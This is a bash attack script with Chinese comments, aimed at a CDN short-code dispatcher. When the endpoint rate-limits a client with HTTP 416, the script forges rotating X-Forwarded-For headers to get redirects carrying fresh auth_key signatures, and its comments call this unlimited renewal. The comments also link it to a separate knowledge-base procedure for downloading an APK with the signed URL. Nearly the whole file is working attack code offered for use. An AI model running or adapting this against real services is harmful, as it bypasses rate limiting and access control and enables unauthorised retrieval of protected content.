#!/usr/bin/env bash
# 分发 416 IP 限流 → 伪造 X-Forwarded-For 绕过 → 无限续签 auth_key
# 配套：kb:aliyun-ens-cdn-dispatcher-shortcode-302-authkey-bypass-apk-d (id=1416) 拿去读包
# 用法：DIST_HOST=xxx.syvhasjv3.dxnqxw.com SHORTCODE=05e73ec7bd9a0d45 ./dist_shortcode_416_xff_bypass.sh
set -u
DIST_HOST="${DIST_HOST:?set DIST_HOST}"
SHORTCODE="${SHORTCODE:?set SHORTCODE (16hex)}"
ROUNDS="${ROUNDS:-6}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36}"
URL="https://$DIST_HOST/$SHORTCODE"
C="curl -sk --noproxy '*' --max-time 20 -A \"$UA\""

echo "=== [0] 基线：不带任何 IP 头，期望 416（限流态成立）"
code=$(curl -sk --noproxy '*' --max-time 20 -A "$UA" -o /dev/null -w '%{http_code}' "$URL")
echo "status=$code"
if [ "$code" != "416" ]; then
  echo "[!] 不是 416：402=短码失效, 302=本 IP 尚未被限流(再打 1~2 次即可), 403=形态/UA 被拦"
  exit 1
fi

echo "=== [1] 单发一个 XFF，期望立即 302（限流键可伪造）"
hdr=$(mktemp)
curl -sk --noproxy '*' --max-time 20 -A "$UA" -D "$hdr" -o /dev/null \
  -H 'X-Forwarded-For: 203.0.113.7' "$URL"
head -1 "$hdr"; grep -i '^location:' "$hdr"
if ! grep -qi '^location:' "$hdr"; then echo "[!] 加 XFF 仍无 Location"; rm -f "$hdr"; exit 1; fi

echo "=== [2] 每轮换新 XFF，验证 ts/rand 每次都在变（= 可无限续签）"
prev=""
for i in $(seq 1 "$ROUNDS"); do
  ip="198.51.100.$((i+10))"
  loc=$(curl -sk --noproxy '*' --max-time 20 -A "$UA" -o /dev/null -D - \
        -H "X-Forwarded-For: $ip" "$URL" | grep -i '^location:' | tr -d '\r' | sed 's/^[Ll]ocation: *//')
  sig=$(printf '%s' "$loc" | sed -n 's/.*auth_key=\([0-9a-f]*-[0-9a-f]*\).*/\1/p')
  echo "xff=$ip sig=$sig"
  [ -n "$sig" ] && [ "$sig" = "$prev" ] && echo "  [!] 签名未变，疑被缓存"
  prev="$sig"
done
rm -f "$hdr"
echo "=== done. 取到的最新 Location 直接交 1416 的取包步骤（60s 内有效）"

echo "=== [3] 无效头对照（应全部仍 416）"
for h in X-Real-IP X-Client-IP Forwarded CF-Connecting-IP; do
  c=$(curl -sk --noproxy '*' --max-time 20 -A "$UA" -o /dev/null -w '%{http_code}' -H "$h: 203.0.113.7" "$URL")
  echo "$h -> $c"
done